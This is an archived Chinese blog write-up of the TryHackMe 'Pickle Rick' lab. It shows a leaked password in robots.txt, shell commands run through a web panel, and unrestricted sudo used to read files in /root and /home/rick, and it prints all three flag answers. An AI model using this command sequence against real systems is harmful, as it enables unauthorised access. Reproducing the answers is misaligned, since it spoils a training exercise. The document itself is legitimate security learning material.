---
title: TryHackMe靶场记录–Pickle Rick
author: zysgmzb
blog_name: zysgmzb's BLOG - zys的小站
blog_url: https://zysgmzb.club/
source_url: https://zysgmzb.club/index.php/archives/196
published_at: '2023-04-26'
archived_at: '2026-12-29'
category: 10-ctf-writeups
tags:
- 学习文章
summary: Pickle Rick What is the first ingredient that Rick needs? 查看网页源码可以发现用户名提示 接着扫一下
license: 版权归原作者所有
content_hash: sha256:718aad92064b83372c837bfa0477797e2b2902e8191895a94b1d9d00dcae65e5
---

> **原文标题**：TryHackMe靶场记录–Pickle Rick
> **作者 / 博客**：zysgmzb（[zysgmzb's BLOG - zys的小站](https://zysgmzb.club/)）
> **原文链接**：<https://zysgmzb.club/index.php/archives/196>
> **发布日期**：2023-04-26 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

# Pickle Rick

## What is the first ingredient that Rick needs?

查看网页源码可以发现用户名提示

![](./images/01.png)

接着扫一下发现robots.txt以及登录入口

![](./images/02.webp)

访问robots.txt得到密码Wubbalubbadubdub

然后就可以登进后台

发现一个可以执行命令的窗口，先ls一下结果如下

```
Sup3rS3cretPickl3Ingred.txt
assets
clue.txt
denied.php
index.html
login.php
portal.php
robots.txt
```

想用cat结果cat似乎是被就用了，换成tac就可以打开文件了，第一种配方在Sup3rS3cretPickl3Ingred.txt里

```
mr. meeseek hair
```

## What is the second ingredient in Rick’s potion?

运行sudo -l结果如下

```
Matching Defaults entries for www-data on ip-10-10-118-35.eu-west-1.compute.internal:
    env_reset, mail_badpass, secure_path=/usr/local/sbin\:/usr/local/bin\:/usr/sbin\:/usr/bin\:/sbin\:/bin\:/snap/bin

User www-data may run the following commands on ip-10-10-118-35.eu-west-1.compute.internal:
    (ALL) NOPASSWD: ALL
```

也就是说现在可以随便用sudo，于是接下来两部分配方就很好获取了

```
sudo tac /home/rick/secon*
```

```
1 jerry tear
```

## What is the last and final ingredient?

```
sudo tac /root/3rd.txt
```

```
3rd ingredients: fleeb juice
```
